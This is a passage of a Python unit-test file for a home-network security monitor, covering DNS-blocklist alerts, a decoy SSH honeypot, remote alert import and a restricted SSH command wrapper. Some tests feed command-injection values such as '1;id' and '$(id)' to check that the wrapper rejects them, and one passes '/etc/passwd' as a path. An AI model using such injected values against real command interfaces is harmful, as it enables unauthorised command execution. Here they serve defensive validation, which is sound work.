               {"id": 44, "name": "HaGeZi's Threat Intelligence Feeds", "url": "https://x/filter_44.txt"},
               {"id": 30, "name": "Phishing URL Blocklist (PhishTank and OpenPhish)", "url": "u"}]

    def test_security_lists(self):
        self.assertEqual(set(adguard.security_lists(self.FILTERS)), {44, 30})

    def test_classify(self):
        sec = adguard.security_lists(self.FILTERS)
        self.assertEqual(adguard.classify({"reason": "FilteredBlackList", "rules": [{"filter_list_id": 1}]}, sec), (None, None))
        self.assertEqual(adguard.classify({"reason": "FilteredBlackList", "rules": [{"filter_list_id": 44}]}, sec),
                         ("HaGeZi's Threat Intelligence Feeds", True))
        self.assertEqual(adguard.classify({"reason": "FilteredSafeBrowsing"}, sec), ("Safe Browsing", True))
        self.assertEqual(adguard.classify({"reason": "NotFilteredNotFound"}, sec), (None, None))
        self.assertEqual(adguard.classify({"reason": "NotFilteredAllowList", "rules": [{"filter_list_id": 30}]}, sec),
                         ("Phishing URL Blocklist (PhishTank and OpenPhish)", False))

    def test_ts(self):
        self.assertAlmostEqual(adguard.ts("1970-01-01T01:00:01.5+01:00"), 1.5)
        self.assertAlmostEqual(adguard.ts("1970-01-01T00:00:02.123456789Z"), 2.123456789, places=6)

    def test_check_flow(self):
        c = core.db(":memory:")
        core.put_known(c, "ts_device", "nP", {"name": "phone", "ips": ["100.64.0.20"], "new_since": 0})
        log = {"data": []}

        def get(cr, path):
            return {"filters": self.FILTERS} if "filtering" in path else log
        with mock.patch.object(adguard, "creds", return_value=("u", "a", "b")), mock.patch.object(adguard, "get", side_effect=get):
            r, sent = mkrun(c, now=1000)
            log["data"] = [{"client": "100.64.0.20", "time": "1970-01-01T00:15:59Z", "reason": "NotFilteredNotFound"}]
            adguard.check(r)
            self.assertEqual(sent, [])
            log["data"] = [
                {"client": "100.64.0.20", "time": "1970-01-01T00:16:30Z", "reason": "FilteredBlackList",
                 "rules": [{"filter_list_id": 44}], "question": {"name": "c2.evil.example"}},
                {"client": "100.64.0.13", "time": "1970-01-01T00:16:40Z", "reason": "NotFilteredNotFound"},
                {"client": "100.64.0.20", "time": "1970-01-01T00:15:59Z", "reason": "FilteredSafeBrowsing"},  # alt
            ]
            r2, sent2 = mkrun(c, now=1060)
            adguard.check(r2)
        self.assertEqual(len(sent2), 2)
        self.assertEqual(sent2[0], "⚠️ pi-base: gefährliche Domain evil.example blockiert (HaGeZi's Threat Intelligence "
                                   "Feeds) · phone (100.64.0.20) · c2.evil.example")
        self.assertIn("DNS-Anfragen von unbekanntem Gerät 100.64.0.13", sent2[1])

    def _flow(self, c, now, entries, send_list=None):
        log = {"data": entries}

        def get(cr, path):
            return {"filters": self.FILTERS} if "filtering" in path else log
        with mock.patch.object(adguard, "creds", return_value=("u", "a", "b")), mock.patch.object(adguard, "get", side_effect=get):
            r, sent = mkrun(c, now=now)
            adguard.check(r)
        return sent

    @staticmethod
    def _e(ip, t, dom, reason="FilteredSafeBrowsing", rules=None):
        return {"client": ip, "time": t, "reason": reason, "rules": rules or [], "question": {"name": dom + "."}}

    def test_blocked_dedupe_per_registrable_domain_24h(self):
        """Fall 29./30.11.: assets./cdn.contentsvc.com von laptop und iPhone -> 1 ⚠️ je 24 h, Rest nur Zähler."""
        c = core.db(":memory:")
        for ip in ("100.64.0.12", "100.64.0.20"):
            core.put_known(c, "dns_client", ip, {"name": "x"})
        self._flow(c, 1000, [])                                                         # Basis
        burst = [self._e("100.64.0.12", "1970-01-01T00:20:00Z", "assets.contentsvc.com"),
                 self._e("100.64.0.12", "1970-01-01T00:20:01Z", "cdn.contentsvc.com"),
                 self._e("100.64.0.20", "1970-01-01T00:20:02Z", "cdn.contentsvc.com")]
        sent = self._flow(c, 1300, burst)
        self.assertEqual(len(sent), 1)
        self.assertTrue(sent[0].startswith("⚠️ pi-base: gefährliche Domain contentsvc.com blockiert (Safe Browsing)"))
        later = [self._e("100.64.0.12", "1970-01-01T05:00:00Z", "assets.contentsvc.com")]
        self.assertEqual(self._flow(c, 18100, later), [])                               # 5 h später: still
        self.assertEqual(c.execute("select repeats from alerts where key='dnssec:contentsvc.com'").fetchone()[0], 3)
        again = [self._e("100.64.0.12", "1970-01-02T00:30:00Z", "cdn.contentsvc.com")]
        self.assertEqual(len(self._flow(c, 88300, again)), 1)                           # nach 24 h wieder 1×

    def test_not_blocked_is_red_and_allowlist_file_silences(self):
        c = core.db(":memory:")
        core.put_known(c, "dns_client", "100.64.0.12", {"name": "x"})
        self._flow(c, 1000, [])
        sent = self._flow(c, 1300, [self._e("100.64.0.12", "1970-01-01T00:20:00Z", "a.bad.example",
                                            reason="NotFilteredAllowList", rules=[{"filter_list_id": 44}])])
        self.assertEqual(len(sent), 1)
        self.assertTrue(sent[0].startswith("🚨 pi-base: gefährliche Domain bad.example NICHT blockiert"))
        with tempfile.TemporaryDirectory() as d, mock.patch.object(core, "DNS_ALLOW", Path(d) / "dns-allow.txt"):
            core.dns_allow_add("cdn.contentsvc.com")
            sent = self._flow(c, 1400, [self._e("100.64.0.12", "1970-01-01T00:22:00Z", "assets.contentsvc.com")])
            self.assertEqual(sent, [])
            self.assertIn("contentsvc.com", (Path(d) / "dns-allow.txt").read_text())

    def test_without_creds(self):
        r, sent = mkrun()
        with mock.patch.object(adguard, "creds", return_value=None):
            self.assertIn("kein Zugang", adguard.check(r))


class Honeypot(unittest.TestCase):
    def test_connection_raises_one_alert_per_source(self):
        c = core.db(":memory:")
        sent = []
        pot = honeypot.Pot(c, core.config(), send=lambda m, i, cf: sent.append(m) or True)

        async def go():
            srv = await asyncio.start_server(lambda r, w: pot.handle(r, w, 2223, "ssh"), "127.0.0.1", 0)
            port = srv.sockets[0].getsockname()[1]
            for _ in range(2):
                rd, wr = await asyncio.open_connection("127.0.0.1", port)
                banner = await rd.readline()
                wr.write(b"SSH-2.0-Nmap\r\n")
                await wr.drain()
                await rd.read()
                wr.close()
            await asyncio.sleep(0.1)
            srv.close()
            return banner
        banner = asyncio.run(go())
        self.assertTrue(banner.startswith(b"SSH-2.0-OpenSSH"))
        self.assertEqual(len(sent), 1)
        self.assertIn("Köder-Port 2223 (ssh) berührt von 127.0.0.1 (lokal): „SSH-2.0-Nmap“", sent[0])


class Readers(unittest.TestCase):
    """Echte Sentinel-DB -> die Leser auf main (Wochenbericht, Security-Bot /alarme) verstehen sie."""
    def test_readers_on_real_db(self):
        import importlib.util
        import time as _t
        d = Path(tempfile.mkdtemp())
        db = d / "sentinel-data" / "sentinel.db"
        c = core.db(db)
        now = int(_t.time())
        core.alert(c, "ssh", "ssh:pi:1.2.3.4", "SSH-Login pi von 1.2.3.4 (Internet)", now=now - 60,
                   send=lambda *a: True, host_name="pi-base")
        core.alert(c, "port", "port:x", "neuer offener Port 0.0.0.0:4444", sev="⚠️", now=now - 30,
                   send=lambda *a: True, host_name="pi-base")
        c.close()

        def load(rel, name):
            path = core.ROOT / rel
            if not path.exists():
                self.skipTest(f"{rel} fehlt")
            sys.path.insert(0, str(path.parent))
            spec = importlib.util.spec_from_file_location(name, path)
            m = importlib.util.module_from_spec(spec)
            spec.loader.exec_module(m)
            return m
        report = load("security/report/report.py", "sn_report")
        self.assertEqual(report.sentinel_alarms(db), 2)
        sys.path.insert(0, str(core.ROOT / "security" / "radar"))
        import bot  # noqa: E402
        t = bot.alarme_text(db)
        self.assertIn("🚨 pi-base: SSH-Login pi von 1.2.3.4 (Internet)", t)
        self.assertLess(t.index("Port"), t.index("SSH-Login"))     # neueste zuerst
        self.assertIn("2 Alarme 24 h", bot.sentinel_line(db))


class Accept(unittest.TestCase):
    def test_accept_own_change_no_alarm(self):
        d = Path(tempfile.mkdtemp())
        f = d / "tailscale.env"
        f.write_text("A=1\n")
        c = core.db(":memory:")
        with mock.patch.object(hw, "watched_files", return_value=[str(f)]), \
                mock.patch.object(hw, "dir_names", return_value=[]):
            self.assertEqual(hw.accept_files(c, [str(f)]), "noch keine Basis")
            r, sent = mkrun(c)
            hw.check_files(r)
            f.write_text("A=2\n")
            self.assertEqual(hw.accept_files(c, [str(f), "/etc/passwd"]), "übernommen: 1")
            r2, sent2 = mkrun(c, now=r.now + 60)
            hw.check_files(r2)
            f.write_text("A=3\n")
            r3, sent3 = mkrun(c, now=r.now + 120)
            hw.check_files(r3)
        self.assertEqual((sent, sent2), ([], []))
        self.assertEqual(len(sent3), 1)
        self.assertIn("Datei geändert", sent3[0])


class Simulate(unittest.TestCase):
    def test_simulate_counts_without_sending(self):
        lines = "\n".join(json.dumps(jentry("sshd", f"Accepted password for x from 1.2.3.{i % 2} port 1 ssh2")) for i in range(3))
        d = tempfile.mkdtemp()
        with mock.patch.object(core, "DATA", Path(d)), mock.patch.object(sentinel.hostwatch, "sh", return_value=(0, lines, "")), \
                mock.patch.object(core, "deliver", side_effect=AssertionError("darf nicht senden")):
            n, agg = sentinel.simulate(24)
        self.assertEqual(n, 3)
        self.assertEqual(sum(agg.values()), 3)
        self.assertEqual(len(agg), 2)


class Remote(unittest.TestCase):
    def test_import_and_stale(self):
        c = core.db(":memory:")
        r, sent = mkrun(c, now=10_000)
        data = {"last_run": 10_000 - 60, "alerts": [{"id": 1, "ts": 9000, "kind": "ssh", "key": "k", "sev": "🚨", "text": "x"}]}
        self.assertEqual(sentinel.import_remote(r, "pi-services", data), (1, False))
        self.assertEqual(sentinel.import_remote(r, "pi-services", data), (0, False))   # keine Doppelten
        self.assertEqual(core.counts(c, 7, 10_000), {"pi-services": 1})
        data["last_run"] = 10_000 - 1000
        sentinel.import_remote(r, "pi-services", data)
        sentinel.import_remote(r, "pi-services", data)
        self.assertEqual(sent, ["⚠️ pi-base: Wächter auf pi-services läuft nicht (letzter Lauf vor 16 Min)"])

    def test_export_only_local(self):
        c = core.db(":memory:")
        core.alert(c, "t", "k", "x", now=100, send=lambda *a: True, host_name="pi-services")
        r, _ = mkrun(c)
        sentinel.import_remote(r, "other", {"last_run": r.now, "alerts": [{"id": 5, "ts": 100, "text": "y"}]})
        e = core.export(c, days=7, now=200)
        self.assertEqual([a["text"] for a in e["alerts"]], ["x"])
        self.assertIn("sender", e)

    def test_ok_only_local_alerts(self):
        c = core.db(":memory:")
        core.alert(c, "t", "k", "x", allow_key="ssh:1.2.3.4", now=100, send=lambda *a: True, host_name="pi-services")
        r, _ = mkrun(c)
        sentinel.import_remote(r, "other", {"last_run": r.now, "alerts": [{"id": 9, "ts": 100, "text": "y"}]})
        self.assertIn("ssh:1.2.3.4", core.allow_alert(c, 1, now=100))
        self.assertEqual(core.allow_alert(c, 2, now=100), "Alarm nicht gefunden")    # importierter Fremd-Alarm


class AgentSh(unittest.TestCase):
    """ops/admin/agent.sh: neue Sentinel-Befehle (Forced Command auf pi-services) – nur Ziffern, nichts anderes."""
    def sh(self, *args, stdin="", env=None):
        e = dict(os.environ, AGENT_DRY="1", **(env or {}))
        p = subprocess.run(["bash", str(core.ROOT / "ops/admin/agent.sh"), *args], capture_output=True, text=True,
                           env=e, input=stdin)
        return p.returncode, p.stdout + p.stderr

    def test_sentinel_export_and_ok(self):
        self.assertIn("sentinel.py export", self.sh("sentinel")[1])
        self.assertIn("sentinel.py ok 12", self.sh("sentinel", "ok", "12")[1])
        rc, out = self.sh(env={"SSH_ORIGINAL_COMMAND": "sentinel ok 7"})
        self.assertEqual(rc, 0)
        self.assertIn("ok 7", out)
        for bad in (("sentinel", "ok", "1;id"), ("sentinel", "ok"), ("sentinel", "allow", "x"), ("sentinel", "ok", "1", "2")):
            self.assertEqual(self.sh(*bad)[0], 2, bad)
        self.assertEqual(self.sh(env={"SSH_ORIGINAL_COMMAND": "sentinel ok $(id)"})[0], 2)

    def test_security_token_checks_format(self):
        tok = "123456789:" + "A" * 35
        self.assertEqual(self.sh("security-token", stdin="kaputt\n")[0], 2)
        self.assertEqual(self.sh("security-token", stdin=f"{tok}\nx;y\n")[0], 2)
        self.assertEqual(self.sh("security-token", "x", stdin=f"{tok}\n")[0], 2)
        rc, out = self.sh("security-token", stdin=f"{tok}\n12\n")
        self.assertEqual((rc, out.strip()), (0, "DRY: security-token ok (Thema 12)"))
        self.assertNotIn(tok, out)


if __name__ == "__main__":
    unittest.main()
